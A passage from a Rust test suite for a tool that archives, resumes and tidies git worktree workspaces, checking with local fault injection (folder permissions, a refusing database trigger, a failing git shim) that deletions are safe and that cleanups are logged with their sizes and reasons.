    async fn an_archive_that_cannot_put_the_only_copy_back_changes_nothing() {
        let setup = Setup::new();
        let remote = setup.project(&[("README.md", "hello\n")]);
        let id = setup.create(&remote, "main", "only-copy").await;
        let worktree = setup.folder_of(remote.project, id);
        std::fs::write(worktree.join("notes.txt"), "mine").unwrap();
        let folder = moved_aside(&setup, id, &worktree);
        let home = worktree.parent().unwrap();
        chmod(home, 0o555);

        let refused = setup.workspaces.archive(id, false).await;
        chmod(home, 0o755);

        let error = refused.unwrap_err();
        assert!(
            matches!(error, WorkspaceError::Stranded { workspace, .. } if workspace == id),
            "{error:?}"
        );
        assert!(error.to_string().contains("was not archived"), "{error}");
        assert!(!setup.record(id).unwrap().deleted);
        assert!(folder.join("notes.txt").exists());

        let refused = setup.workspaces.archive(id, false).await;
        assert!(
            matches!(refused, Err(WorkspaceError::Dirty(_))),
            "{refused:?}"
        );
        assert!(worktree.join("notes.txt").exists());
    }

    #[tokio::test]
    async fn an_old_copy_left_in_removing_does_not_stop_an_archive() {
        let setup = Setup::new();
        let remote = setup.project(&[("README.md", "hello\n")]);
        let id = setup.create(&remote, "main", "both").await;
        let worktree = setup.folder_of(remote.project, id);
        put_aside(&setup, id);

        setup.workspaces.archive(id, false).await.unwrap();

        assert!(setup.record(id).unwrap().deleted);
        assert!(!worktree.exists());
        emptied(&removing(&setup)).await;
    }

    #[tokio::test]
    async fn a_forced_archive_goes_on_when_the_only_copy_cannot_be_put_back() {
        let setup = Setup::new();
        let remote = setup.project(&[("README.md", "hello\n")]);
        let id = setup.create(&remote, "main", "only-copy").await;
        let worktree = setup.folder_of(remote.project, id);
        std::fs::write(worktree.join("notes.txt"), "mine").unwrap();
        moved_aside(&setup, id, &worktree);
        let home = worktree.parent().unwrap();
        chmod(home, 0o555);

        let archived = setup.workspaces.archive(id, true).await;
        chmod(home, 0o755);

        archived.unwrap();
        assert!(setup.record(id).unwrap().deleted);
        assert!(!worktree.exists());
        emptied(&removing(&setup)).await;
    }

    #[tokio::test]
    async fn a_workspace_whose_folder_is_named_for_its_branch_gets_it_back_there() {
        for by in BOTH {
            let setup = Setup::new();
            let remote = setup.project(&[("README.md", "hello\n")]);
            let (id, worktree) = setup.p1_workspace(&remote, "by-branch").await;
            std::fs::write(worktree.join("notes.txt"), "mine").unwrap();
            let folder = moved_aside(&setup, id, &worktree);

            by.settles(&setup.workspaces).await;

            assert!(!folder.exists(), "{by:?}");
            assert_eq!(
                git(&worktree, &["status", "--porcelain"]).trim(),
                "?? notes.txt",
                "{by:?}"
            );
            assert!(
                !setup
                    .workspaces
                    .inner
                    .id_folder(remote.project, id)
                    .exists()
            );
        }
    }

    fn git_that_cannot_list_worktrees(dir: &Path) -> PathBuf {
        let (script, ..) = holding_git(dir);
        let text = std::fs::read_to_string(&script).unwrap();
        let text = text.replacen(
            "#!/bin/sh\n",
            "#!/bin/sh\n[ \"$1 $2\" = 'worktree list' ] && exit 1\n",
            1,
        );
        std::fs::write(&script, text).unwrap();
        script
    }

    #[tokio::test]
    async fn a_live_workspaces_folder_waits_while_git_cannot_list_the_worktrees() {
        for by in BOTH {
            let setup = Setup::new();
            let remote = setup.project(&[("README.md", "hello\n")]);
            let (id, worktree) = setup.p1_workspace(&remote, "by-branch").await;
            std::fs::write(worktree.join("notes.txt"), "mine").unwrap();
            let folder = moved_aside(&setup, id, &worktree);
            let broken = setup
                .workspaces_as(setup.me, setup.store.clone())
                .with_git(&git_that_cannot_list_worktrees(setup.remotes.path()));
            let logs = Logged::default();
            let guard = logs.capture();

            by.settles(&broken).await;

            drop(guard);
            assert!(folder.join("notes.txt").exists(), "{by:?} moved it");
            assert!(!worktree.exists(), "{by:?}");
            let text = logs.text();
            assert!(
                text.contains("the worktrees of a live workspace's project could not be read"),
                "{text}"
            );

            by.settles(&setup.workspaces).await;

            assert!(!folder.exists(), "{by:?}");
            assert!(worktree.join("notes.txt").exists(), "{by:?}");
        }
    }

    #[cfg(not(target_os = "linux"))]
    #[test]
    fn a_mount_point_is_refused_where_no_mount_table_is_read() {
        let error =
            writable::make_deletable(Path::new("/dev"), &writable::system_mounts()).unwrap_err();
        assert!(error.to_string().contains("is a mount point"), "{error}");
    }

    #[tokio::test]
    async fn an_archive_stopped_part_way_ends_as_its_record_says() {
        for by in BOTH {
            for after in [
                StoppedAfter::TheMove,
                StoppedAfter::GitForgot,
                StoppedAfter::TheRecord,
            ] {
                let setup = Setup::new();
                let remote = setup.project(&[("README.md", "hello\n")]);
                let id = setup.create(&remote, "main", "stopped").await;
                let worktree = setup.folder_of(remote.project, id);
                std::fs::write(worktree.join("notes.txt"), "mine").unwrap();
                archive_stopped(&setup, id, after).await;
                assert!(!worktree.exists());

                by.settles_after_a_stop(&setup).await;
                emptied(&removing(&setup)).await;

                let archived = after == StoppedAfter::TheRecord;
                assert_eq!(setup.record(id).unwrap().deleted, archived);
                assert_eq!(
                    worktree.join("notes.txt").exists(),
                    !archived,
                    "{by:?} after {after:?}"
                );
            }
        }
    }

    #[tokio::test]
    async fn an_archive_that_cannot_store_its_record_deletes_nothing() {
        for detached in [false, true] {
            let setup = Setup::new();
            let remote = setup.project(&[("README.md", "hello\n")]);
            let id = setup.create(&remote, "main", "unstored").await;
            let worktree = setup.folder_of(remote.project, id);
            if detached {
                detach(&setup, remote.project, "unstored");
            }
            std::fs::write(worktree.join("notes.txt"), "mine").unwrap();
            let db = rusqlite::Connection::open(setup.data.path().join("foundry.db")).unwrap();
            db.execute_batch(
                "CREATE TRIGGER refuse_workspace_update BEFORE UPDATE ON records
                 WHEN NEW.kind = 'workspace'
                 BEGIN SELECT RAISE(ABORT, 'refused by the test'); END;",
            )
            .unwrap();

            let refused = setup.workspaces.archive(id, true).await;
            tokio::time::sleep(Duration::from_millis(300)).await;

            assert!(refused.is_err());
            assert!(!setup.record(id).unwrap().deleted);
            assert!(
                aside(&setup, id).join("notes.txt").exists(),
                "deleted before the record said archived, detached: {detached}"
            );
            By::Tidy.settles(&setup.workspaces).await;
            assert!(worktree.join("notes.txt").exists());
        }
    }

    #[tokio::test]
    async fn an_archive_of_a_detached_folder_deletes_it() {
        let setup = Setup::new();
        let remote = setup.project(&[("README.md", "hello\n")]);
        let id = setup.create(&remote, "main", "adrift").await;
        let worktree = setup.folder_of(remote.project, id);
        detach(&setup, remote.project, "adrift");
        assert!(worktree.exists());

        setup.workspaces.archive(id, true).await.unwrap();

        assert!(!worktree.exists());
        emptied(&removing(&setup)).await;
    }

    #[tokio::test]
    async fn resume_and_a_second_archive_never_meet_the_first_deletion() {
        let mut setup = Setup::new();
        let paused = Arc::new(Paused::default());
        with_mounts(&mut setup, paused.mounts());
        let remote = setup.project(&[("README.md", "hello\n")]);
        let id = setup.create(&remote, "main", "again").await;
        let worktree = setup.folder_of(remote.project, id);
        let whole = || {
            assert!(worktree.join("README.md").exists());
            assert_eq!(git(&worktree, &["status", "--porcelain"]).trim(), "");
        };

        setup.workspaces.archive(id, false).await.unwrap();
        paused.reached(1).await;
        assert_eq!(resume(&setup, id).await.unwrap(), Restored::Ready);
        whole();
        setup.workspaces.archive(id, false).await.unwrap();
        paused.reached(2).await;
        assert!(!worktree.exists());
        assert_eq!(resume(&setup, id).await.unwrap(), Restored::Ready);
        whole();
        By::Tidy.settles(&setup.workspaces).await;

        paused.go();
        emptied(&removing(&setup)).await;
        until(|| nothing_is_being_deleted(&setup)).await;

        whole();
        assert_eq!(paused.seen().len(), 2);
        assert!(!setup.record(id).unwrap().deleted);
    }

    #[tokio::test]
    async fn resume_after_a_stop_settles_the_old_folder_first() {
        let mut setup = Setup::new();
        let paused = Arc::new(Paused::default());
        with_mounts(&mut setup, paused.mounts());
        let remote = setup.project(&[("README.md", "hello\n")]);
        let id = setup.create(&remote, "main", "back").await;
        let worktree = setup.folder_of(remote.project, id);
        std::fs::write(worktree.join("notes.txt"), "old").unwrap();
        archive_stopped(&setup, id, StoppedAfter::TheRecord).await;

        assert_eq!(resume(&setup, id).await.unwrap(), Restored::Ready);

        assert!(!aside(&setup, id).exists());
        assert!(worktree.join("README.md").exists());
        assert!(!worktree.join("notes.txt").exists());
        paused.go();
        emptied(&removing(&setup)).await;
        assert!(worktree.join("README.md").exists());
    }

    #[tokio::test]
    async fn resume_that_cannot_settle_the_old_folder_changes_nothing_and_can_be_tried_again() {
        for shut in [0o555, 0o000] {
            let setup = Setup::new();
            let remote = setup.project(&[("README.md", "hello\n")]);
            let id = setup.create(&remote, "main", "shut").await;
            let worktree = setup.folder_of(remote.project, id);
            archive_stopped(&setup, id, StoppedAfter::TheRecord).await;
            let record = setup.record(id).unwrap();
            let clone = setup.clone_of(remote.project);
            let listed = git(&clone, &["worktree", "list", "--porcelain"]);
            chmod(&removing(&setup), shut);

            let refused = resume(&setup, id).await;
            chmod(&removing(&setup), 0o755);

            let refused = refused.unwrap_err().to_string();
            assert!(refused.contains(&id.to_string()), "{refused}");
            assert!(refused.contains("nothing was changed"), "{refused}");
            assert!(!worktree.exists());
            assert!(aside(&setup, id).join("README.md").exists());
            assert_eq!(setup.record(id).unwrap(), record);
            assert_eq!(git(&clone, &["worktree", "list", "--porcelain"]), listed);
            assert!(nothing_is_being_deleted(&setup));

            assert_eq!(resume(&setup, id).await.unwrap(), Restored::Ready);
            assert!(worktree.join("README.md").exists());
            emptied(&removing(&setup)).await;
        }
    }

    #[tokio::test]
    async fn resume_of_a_worktree_a_stopped_resume_made_settles_the_old_folder_too() {
        let setup = Setup::new();
        let remote = setup.project(&[("README.md", "hello\n")]);
        let id = setup.create(&remote, "main", "half").await;
        let worktree = setup.folder_of(remote.project, id);
        setup.workspaces.archive(id, false).await.unwrap();
        emptied(&removing(&setup)).await;
        let branch = setup.body(id).branch;
        git(
            &setup.clone_of(remote.project),
            &[
                "worktree",
                "add",
                "-q",
                &worktree.to_string_lossy(),
                &branch,
            ],
        );
        put_aside(&setup, id);

        assert_eq!(resume(&setup, id).await.unwrap(), Restored::Ready);

        assert!(!aside(&setup, id).exists());
        emptied(&removing(&setup)).await;
        assert!(worktree.join("README.md").exists());
    }

    #[tokio::test]
    async fn a_mount_fails_the_try_before_anything_is_deleted_and_each_tidy_tries_again() {
        let mut setup = Setup::new();
        let mounted = Arc::new(AtomicBool::new(true));
        let tries = Arc::new(Mutex::new(0));
        let (answer, count) = (Arc::clone(&mounted), Arc::clone(&tries));
        with_mounts(
            &mut setup,
            Arc::new(move |folder| {
                *count.lock().unwrap() += 1;
                Ok(answer
                    .load(Ordering::SeqCst)
                    .then(|| folder.join("cache").join("data")))
            }),
        );
        let folder = aside(&setup, WorkspaceId::random());
        read_only_tree(&folder);
        let logs = Logged::default();
        let _guard = logs.capture();

        for pass in 1..=2 {
            By::Tidy.settles(&setup.workspaces).await;
            until(|| *tries.lock().unwrap() == pass && nothing_is_being_deleted(&setup)).await;
            assert_eq!(mode(&folder), 0o555);
            assert_eq!(mode(&folder.join("cache/mod@v1/pkg")), 0o555);
            assert!(folder.join("cache/mod@v1/pkg/file.go").exists());
        }
        let text = logs.text();
        let line = text
            .lines()
            .find(|l| l.contains("could not be deleted"))
            .unwrap_or_else(|| panic!("no line says the deletion failed: {text}"));
        assert!(line.contains("WARN"), "{line}");
        assert!(line.contains("the next tidy tries again"), "{line}");
        assert!(line.contains("cache/data"), "{line}");

        mounted.store(false, Ordering::SeqCst);
        By::Tidy.settles(&setup.workspaces).await;
        emptied(&removing(&setup)).await;
    }

    #[test]
    fn the_mount_table_names_what_is_mounted_at_or_under_a_folder() {
        let table = b"22 1 8:1 / / rw,relatime shared:1 - ext4 /dev/sda1 rw\n\
            40 22 8:1 /home /data/removing/one/a\\040b\\134c rw - ext4 /dev/sda1 rw\n\
            41 22 0:5 / /data/removing/two rw shared:2 master:1 - tmpfs tmpfs rw\n\
            42 22 0:5 / /data/removing/three-more rw - tmpfs tmpfs rw\n";
        let mounted = |top: &str| writable::mounted_in(table, Path::new(top));
        assert_eq!(
            mounted("/data/removing/one"),
            Some(PathBuf::from("/data/removing/one/a b\\c"))
        );
        assert_eq!(
            mounted("/data/removing/two"),
            Some(PathBuf::from("/data/removing/two"))
        );
        assert_eq!(mounted("/data/removing/three"), None);
        assert_eq!(mounted("/data/removing/two/under"), None);
    }

    #[cfg(target_os = "linux")]
    #[test]
    fn this_machines_mounts_are_read() {
        let mounts = writable::system_mounts();
        assert_eq!(mounts(Path::new("/proc")).unwrap(), Some("/proc".into()));
        let plain = TempDir::new().unwrap();
        assert_eq!(mounts(plain.path()).unwrap(), None);
    }

    #[cfg(target_os = "linux")]
    #[test]
    fn a_folder_whose_mode_cannot_change_fails_the_pass_and_is_named() {
        let fixed = Path::new("/proc/self/fd");
        assert_eq!(mode(fixed), 0o500);
        let mounts: MountsIn = Arc::new(|_| Ok(None));
        let error = writable::make_deletable(fixed, &mounts).unwrap_err();
        assert!(error.to_string().contains("/proc/self/fd"), "{error}");
    }

    #[tokio::test]
    async fn a_cache_being_deleted_is_not_deleted_again_by_a_tidy() {
        let mut setup = Setup::new();
        let paused = Arc::new(Paused::default());
        let remote = setup.project(&[(".gitignore", "target/\n")]);
        with_mounts(&mut setup, paused.mounts());
        let id = setup.create(&remote, "main", "built").await;
        let target = setup.folder_of(remote.project, id).join("target");
        read_only_tree(&target.join("debug"));
        std::fs::write(
            target.join("CACHEDIR.TAG"),
            "Signature: 8a477f597d28d172789f06886806bc55\n",
        )
        .unwrap();
        let last_change = setup.workspaces.inner.last_change(id).await.unwrap();
        setup
            .workspaces
            .clear_caches(id, last_change)
            .await
            .unwrap();
        paused.reached(1).await;
        assert!(!target.exists());

        By::Tidy.settles(&setup.workspaces).await;
        tokio::time::sleep(Duration::from_millis(200)).await;

        assert_eq!(paused.seen().len(), 1);
        paused.go();
        emptied(&removing(&setup)).await;
        until(|| nothing_is_being_deleted(&setup)).await;
    }
}

mod cleanups {
    use std::os::unix::fs::MetadataExt as _;
    use std::sync::atomic::{AtomicBool, Ordering};

    use super::settling::{
        BOTH, By, Paused, StoppedAfter, archive_stopped, aside, chmod, put_aside, resume, until,
        with_mounts,
    };
    use super::tidy_workspaces::{CACHE_TAG, Tidying, cache};
    use super::widened_archive::Widening;
    use super::*;
    use crate::store::cleanups::{Cleaned, Cleanup, CleanupState};
    use crate::usage::unix_now;
    use crate::workspaces::tidy::{BUILD_QUIET_FOR, MERGED_QUIET_FOR, UNSHIPPED_QUIET_FOR};

    const DAY: i64 = 86_400;

    fn rows(setup: &Setup) -> Vec<Cleanup> {
        let store = setup.store.lock().unwrap();
        let mut rows = store.open_cleanups().unwrap();
        rows.extend(store.done_cleanups(None).unwrap());
        rows.sort_by_key(|row| row.id);
        rows
    }

    async fn ended(setup: &Setup, count: usize) -> Vec<Cleanup> {
        until(|| {
            let rows = rows(setup);
            rows.len() == count && rows.iter().all(|row| row.state == CleanupState::Done)
        })
        .await;
        rows(setup)
    }

    async fn only(setup: &Setup) -> Cleanup {
        ended(setup, 1).await.remove(0)
    }

    async fn none(setup: &Setup) {
        tokio::time::sleep(Duration::from_millis(200)).await;
        assert_eq!(rows(setup), []);
    }

    fn is_for(row: &Cleanup, setup: &Setup, id: WorkspaceId, kind: &str, reason: &str) {
        let body = setup.record(id).unwrap().body;
        assert_eq!(
            (
                row.kind.as_str(),
                row.reason.as_str(),
                row.project,
                row.workspace,
                row.name.as_deref()
            ),
            (
                kind,
                reason,
                Some(body.project),
                Some(id),
                Some(body.name.as_str())
            )
        );
    }

    fn written(path: &Path, bytes: usize) -> u64 {
        std::fs::write(path, vec![7; bytes]).unwrap();
        std::fs::File::open(path).unwrap().sync_all().unwrap();
        std::fs::metadata(path).unwrap().blocks() * 512
    }

    fn by_hand() -> Cleaned {
        Cleaned {
            project: Some(ProjectId::random()),
            workspace: Some(WorkspaceId::random()),
            name: Some("stopped".into()),
            kind: "worktree",
            reason: "archived by hand",
        }
    }

    fn started(setup: &Setup, folder: WorkspaceId) -> i64 {
        let mut store = setup.store.lock().unwrap();
        store.start_cleanup(folder, unix_now(), &by_hand()).unwrap()
    }

    #[tokio::test]
    async fn an_archive_by_a_person_is_logged_with_its_size() {
        let mut setup = Setup::new();
        let paused = Arc::new(Paused::default());
        with_mounts(&mut setup, paused.mounts());
        let remote = setup.project(&[(".gitignore", "out/\n")]);
        let id = setup.create(&remote, "main", "mine").await;
        let worktree = setup.folder_of(remote.project, id);
        std::fs::create_dir(worktree.join("out")).unwrap();
        let size = written(&worktree.join("out/big.bin"), 300_000);
        let before = unix_now();

        setup.workspaces.archive(id, false).await.unwrap();
        paused.reached(1).await;

        let waiting = rows(&setup).remove(0);
        is_for(&waiting, &setup, id, "worktree", "archived by hand");
        assert_eq!(waiting.state, CleanupState::Waiting);
        assert_eq!((waiting.ended, waiting.bytes), (None, None));
        let folder = waiting.folder.unwrap();
        assert!(aside(&setup, folder).exists());
        assert!((before..=unix_now()).contains(&waiting.at));

        paused.go();
        let done = only(&setup).await;
        is_for(&done, &setup, id, "worktree", "archived by hand");
        assert!(done.bytes.unwrap() >= size, "{done:?}");
        assert!(done.ended.unwrap() >= done.at);
        assert_eq!((done.tries, done.error), (0, None));
        assert!(!aside(&setup, folder).exists());
    }

    #[tokio::test]
    async fn an_archive_of_a_factory_workspace_is_logged_as_the_factorys_whoever_asked() {
        for (restarted, force) in [(false, false), (true, true)] {
            let mut setup = Setup::new();
            let remote = setup.project(&[("README.md", "hello\n")]);
            let id = setup
                .make(
                    &remote,
                    "built",
                    new_branch("main", "fac/1-1"),
                    Provision::None,
                    tag(remote.project, "1"),
                )
                .await
                .unwrap();
            if restarted {
                setup.workspaces = setup.workspaces_as(setup.me, setup.store.clone());
            }

            setup.workspaces.archive(id, force).await.unwrap();

            let row = only(&setup).await;
            is_for(&row, &setup, id, "worktree", "factory workspace archived");
        }
    }

    #[tokio::test]
    async fn a_merged_workspace_the_tidy_archives_is_logged_as_merged() {
        let t = Tidying::new();
        let (id, _, head) = t.pushed("merged").await;
        let mut tidy = t.tidy("MERGED", &head);

        tidy.pass().await;
        t.clock.advance(MERGED_QUIET_FOR);
        tidy.pass().await;

        let row = only(&t.setup).await;
        is_for(&row, &t.setup, id, "worktree", "merged, quiet for 1 hour");
    }

    #[tokio::test]
    async fn an_unshipped_workspace_the_tidy_archives_is_logged_as_nothing_to_ship() {
        let t = Widening::new();
        let (id, _) = t.unshipped("empty").await;
        let mut tidy = t.tidy("[]");

        t.quiet(&mut tidy, UNSHIPPED_QUIET_FOR).await;

        let row = only(&t.setup).await;
        let reason = "nothing to ship, quiet for 24 hours";
        is_for(&row, &t.setup, id, "worktree", reason);
    }

    #[tokio::test]
    async fn a_build_cache_the_tidy_clears_is_logged_as_build_files() {
        let t = Tidying::new();
        let (id, worktree, head) = t.pushed("built").await;
        cache(&worktree, "target", Some(CACHE_TAG));
        let mut tidy = t.tidy("OPEN", &head);

        tidy.pass().await;
        t.clock.advance(BUILD_QUIET_FOR);
        tidy.pass().await;

        let row = only(&t.setup).await;
        is_for(&row, &t.setup, id, "build_files", "quiet for 12 hours");
        assert!(row.bytes.is_some());
        assert!(worktree.exists());
    }

    #[tokio::test]
    async fn an_archived_workspaces_folder_an_earlier_run_left_is_logged_as_that() {
        for by in BOTH {
            let setup = Setup::new();
            let remote = setup.project(&[("README.md", "hello\n")]);
            let id = setup.create(&remote, "main", "left").await;
            archive_stopped(&setup, id, StoppedAfter::TheRecord).await;

            by.settles_after_a_stop(&setup).await;

            let row = only(&setup).await;
            is_for(&row, &setup, id, "worktree", "left by an earlier run");
        }
    }

    #[tokio::test]
    async fn an_old_folder_a_resume_deletes_is_logged_as_left_by_an_earlier_run() {
        let setup = Setup::new();
        let remote = setup.project(&[("README.md", "hello\n")]);
        let id = setup.create(&remote, "main", "left").await;
        archive_stopped(&setup, id, StoppedAfter::TheRecord).await;

        assert_eq!(resume(&setup, id).await.unwrap(), Restored::Ready);

        let row = only(&setup).await;
        is_for(&row, &setup, id, "worktree", "left by an earlier run");
    }

    #[tokio::test]
    async fn a_folder_with_no_record_is_logged_as_unknown() {
        for by in BOTH {
            let setup = Setup::new();
            let folder = WorkspaceId::random();
            put_aside(&setup, folder);

            by.settles(&setup.workspaces).await;

            let row = only(&setup).await;
            assert_eq!(
                (row.kind.as_str(), row.reason.as_str()),
                ("unknown", "left by an earlier run")
            );
            assert_eq!((row.project, row.workspace, row.name), (None, None, None));
            assert_eq!(row.folder, Some(folder));
        }
    }

    #[tokio::test]
    async fn a_removal_in_place_is_logged_as_done_with_no_size() {
        for detached in [false, true] {
            let setup = Setup::new();
            let remote = setup.project(&[("README.md", "hello\n")]);
            let id = setup.create(&remote, "main", "in-place").await;
            if detached {
                detach(&setup, remote.project, "in-place");
            }
            std::fs::write(removing(&setup), "not a folder").unwrap();
            let before = unix_now();

            setup.workspaces.archive(id, detached).await.unwrap();

            let row = rows(&setup).remove(0);
            is_for(&row, &setup, id, "worktree", "archived by hand");
            assert_eq!(row.state, CleanupState::Done);
            assert_eq!((row.folder, row.bytes, row.tries), (None, None, 0));
            assert!(before <= row.at && row.at <= row.ended.unwrap());
            assert_eq!(rows(&setup).len(), 1);
        }
    }

    #[tokio::test]
    async fn a_folder_git_no_longer_lists_is_logged_once_with_its_size() {
        let setup = Setup::new();
        let remote = setup.project(&[("README.md", "hello\n")]);
        let id = setup.create(&remote, "main", "adrift").await;
        let size = written(
            &detach(&setup, remote.project, "adrift").join("big.bin"),
            30_000,
        );

        setup.workspaces.archive(id, true).await.unwrap();

        let row = only(&setup).await;
        is_for(&row, &setup, id, "worktree", "archived by hand");
        assert!(row.folder.is_some());
        assert!(row.bytes.unwrap() >= size, "{row:?}");
    }

    #[tokio::test]
    async fn an_archive_that_also_deletes_an_old_copy_logs_both() {
        let setup = Setup::new();
        let remote = setup.project(&[("README.md", "hello\n")]);
        let id = setup.create(&remote, "main", "both").await;
        put_aside(&setup, id);

        setup.workspaces.archive(id, false).await.unwrap();

        let rows = ended(&setup, 2).await;
        for row in &rows {
            is_for(row, &setup, id, "worktree", "archived by hand");
        }
        assert_eq!((rows[0].folder, rows[0].bytes), (None, None));
        assert!(rows[1].folder.is_some() && rows[1].bytes.is_some());
    }

    #[tokio::test]
    async fn an_archive_that_is_refused_or_that_git_stops_logs_nothing() {
        let setup = Setup::new();
        let remote = setup.project(&[("README.md", "hello\n")]);
        let dirty = setup.create(&remote, "main", "dirty").await;
        let locked = setup.create(&remote, "main", "locked").await;
        let folder = setup.folder_of(remote.project, dirty);
        std::fs::write(folder.join("notes.txt"), "mine").unwrap();
        let folder = setup.folder_of(remote.project, locked);
        git(
            &setup.clone_of(remote.project),
            &["worktree", "lock", "--", folder.to_str().unwrap()],
        );

        assert!(setup.workspaces.archive(dirty, false).await.is_err());
        assert!(setup.workspaces.archive(locked, true).await.is_err());

        assert!(folder.join("README.md").exists());
        none(&setup).await;
    }

    #[tokio::test]
    async fn a_removal_in_place_that_fails_logs_nothing() {
        for detached in [false, true] {
            let setup = Setup::new();
            let remote = setup.project(&[("README.md", "hello\n")]);
            let id = setup.create(&remote, "main", "in-place").await;
            let folder = setup.folder_of(remote.project, id);
            if detached {
                detach(&setup, remote.project, "in-place");
            }
            std::fs::write(removing(&setup), "not a folder").unwrap();
            chmod(folder.parent().unwrap(), 0o555);

            let refused = setup.workspaces.archive(id, detached).await;
            chmod(folder.parent().unwrap(), 0o755);

            assert!(refused.is_err(), "detached: {detached}");
            assert!(!setup.record(id).unwrap().deleted);
            none(&setup).await;
        }
    }

    #[tokio::test]
    async fn an_archive_that_cannot_store_its_record_logs_nothing() {
        for in_place in [false, true] {
            let setup = Setup::new();
            let remote = setup.project(&[("README.md", "hello\n")]);
            let id = setup.create(&remote, "main", "unstored").await;
            if in_place {
                std::fs::write(removing(&setup), "not a folder").unwrap();
            }
            rusqlite::Connection::open(setup.data.path().join("foundry.db"))
                .unwrap()
                .execute_batch(
                    "CREATE TRIGGER refuse_workspace_update BEFORE UPDATE ON records
                     WHEN NEW.kind = 'workspace'
                     BEGIN SELECT RAISE(ABORT, 'refused by the test'); END;",
                )
                .unwrap();

            assert!(setup.workspaces.archive(id, false).await.is_err());

            none(&setup).await;
        }
    }

    #[tokio::test]
    async fn an_archive_that_finds_no_folder_logs_nothing() {
        for listed in [true, false] {
            let setup = Setup::new();
            let remote = setup.project(&[("README.md", "hello\n")]);
            let id = setup.create(&remote, "main", "gone").await;
            std::fs::remove_dir_all(setup.folder_of(remote.project, id)).unwrap();
            if !listed {
                git(&setup.clone_of(remote.project), &["worktree", "prune"]);
            }

            setup.workspaces.archive(id, true).await.unwrap();

            assert!(setup.record(id).unwrap().deleted);
            none(&setup).await;
        }
    }

    #[tokio::test]
    async fn a_live_workspaces_folder_that_is_put_back_or_left_logs_nothing() {
        for by in BOTH {
            let setup = Setup::new();
            let remote = setup.project(&[("README.md", "hello\n")]);
            let back = setup.create(&remote, "main", "back").await;
            let left = setup.create(&remote, "main", "left").await;
            archive_stopped(&setup, back, StoppedAfter::TheMove).await;
            let kept = put_aside(&setup, left);

            by.settles(&setup.workspaces).await;

            assert!(setup.folder_of(remote.project, back).exists(), "{by:?}");
            assert!(kept.exists(), "{by:?}");
            none(&setup).await;
        }
    }

    #[tokio::test]
    async fn only_files_with_a_single_link_add_to_the_size() {
        let setup = Setup::new();
        let folder = put_aside(&setup, WorkspaceId::random());
        let outside = setup.remotes.path().join("shared.bin");
        written(&outside, 500_000);
        std::fs::create_dir_all(folder.join("deep/er")).unwrap();
        std::fs::hard_link(&outside, folder.join("deep/shared.bin")).unwrap();
        std::os::unix::fs::symlink(&outside, folder.join("link")).unwrap();
        let sizes = [
            written(&folder.join("old.txt"), 3),
            written(&folder.join("deep/one.bin"), 40_000),
            written(&folder.join("deep/er/two.bin"), 90_000),
            std::fs::symlink_metadata(folder.join("link"))
                .unwrap()
                .blocks()
                * 512,
        ];

        By::Tidy.settles(&setup.workspaces).await;

        let row = only(&setup).await;
        assert_eq!(row.bytes, Some(sizes.iter().sum()));
        assert_eq!(std::fs::metadata(&outside).unwrap().len(), 500_000);
    }

    #[tokio::test]
    async fn the_size_is_stored_before_anything_is_deleted() {
        let mut setup = Setup::new();
        let paused = Arc::new(Paused::default());
        with_mounts(&mut setup, paused.mounts());
        let folder = put_aside(&setup, WorkspaceId::random());
        let size = written(&folder.join("old.txt"), 30_000);
        By::Tidy.settles(&setup.workspaces).await;
        paused.reached(1).await;

        let store = setup.store.clone();
        let kept = tokio::task::spawn_blocking(move || {
            let _busy = store.lock().unwrap();
            paused.go();
            std::thread::sleep(Duration::from_millis(300));
            folder.join("old.txt").exists()
        })
        .await
        .unwrap();

        assert!(kept, "the folder went before its size was stored");
        assert_eq!(only(&setup).await.bytes, Some(size));
    }

    #[test]
    fn a_file_that_goes_while_the_folder_is_measured_fails_nothing() {
        let dir = TempDir::new().unwrap();
        let folder = dir.path().join("shrinking");
        let mounts: writable::MountsIn = Arc::new(|_| Ok(None));
        for _ in 0..20 {
            std::fs::create_dir_all(&folder).unwrap();
            let files: Vec<_> = (0..500).map(|n| folder.join(n.to_string())).collect();
            for file in &files {
                std::fs::write(file, "x").unwrap();
            }
            std::thread::scope(|scope| {
                scope.spawn(|| {
                    for file in &files {
                        std::fs::remove_file(file).unwrap();
                    }
                });
                writable::make_deletable(&folder, &mounts).unwrap();
            });
        }
    }

    #[tokio::test]
    async fn a_file_moved_aside_is_measured_too() {
        let setup = Setup::new();
        std::fs::create_dir_all(removing(&setup)).unwrap();
        let size = written(&aside(&setup, WorkspaceId::random()), 20_000);

        By::Tidy.settles(&setup.workspaces).await;

        assert_eq!(only(&setup).await.bytes, Some(size));
    }

    #[tokio::test]
    async fn a_row_a_stopped_run_left_waiting_ends_done_with_its_size() {
        for by in BOTH {
            let setup = Setup::new();
            let folder = WorkspaceId::random();
            let size = written(&put_aside(&setup, folder).join("old.txt"), 10_000);
            let id = started(&setup, folder);

            by.settles_after_a_stop(&setup).await;

            let row = only(&setup).await;
            assert_eq!((row.id, row.bytes, row.tries), (id, Some(size), 0));
            assert_eq!(row.reason, "archived by hand");
            assert_eq!(row.name.as_deref(), Some("stopped"));
        }
    }

    #[tokio::test]
    async fn a_row_whose_folder_is_gone_ends_done_with_no_size_at_the_next_tidy() {
        let setup = Setup::new();
        let waiting = started(&setup, WorkspaceId::random());
        let failed = started(&setup, WorkspaceId::random());
        {
            let mut store = setup.store.lock().unwrap();
            store.measure_cleanup(waiting, 4_096).unwrap();
            store.fail_cleanup(failed, "Permission denied").unwrap();
        }
        let before = unix_now();

        By::Tidy.settles_after_a_stop(&setup).await;

        let rows = rows(&setup);
        assert_eq!(rows.len(), 2);
        for row in rows {
            assert_eq!((row.state, row.bytes), (CleanupState::Done, None));
            assert!(row.ended.unwrap() >= before);
        }
    }

    #[tokio::test]
    async fn a_row_whose_folder_is_being_deleted_is_not_ended_by_a_tidy() {
        let setup = Setup::new();
        let folder = WorkspaceId::random();
        started(&setup, folder);
        let deleting = &setup.workspaces.inner.deleting;
        deleting.lock().unwrap().insert(folder);

        By::Tidy.settles(&setup.workspaces).await;
        assert_eq!(rows(&setup)[0].state, CleanupState::Waiting);

        deleting.lock().unwrap().remove(&folder);
        By::Tidy.settles(&setup.workspaces).await;
        assert_eq!(rows(&setup)[0].state, CleanupState::Done);
    }

    fn a_waiting_and_a_failed_row(setup: &Setup) -> Vec<Cleanup> {
        let (waiting, failed) = (WorkspaceId::random(), WorkspaceId::random());
        for folder in [waiting, failed] {
            put_aside(setup, folder);
            let row = started(setup, folder);
            let mut store = setup.store.lock().unwrap();
            store.measure_cleanup(row, 4_096).unwrap();
            if folder == failed {
                store.fail_cleanup(row, "Permission denied").unwrap();
            }
        }
        let rows = rows(setup);
        assert_eq!(
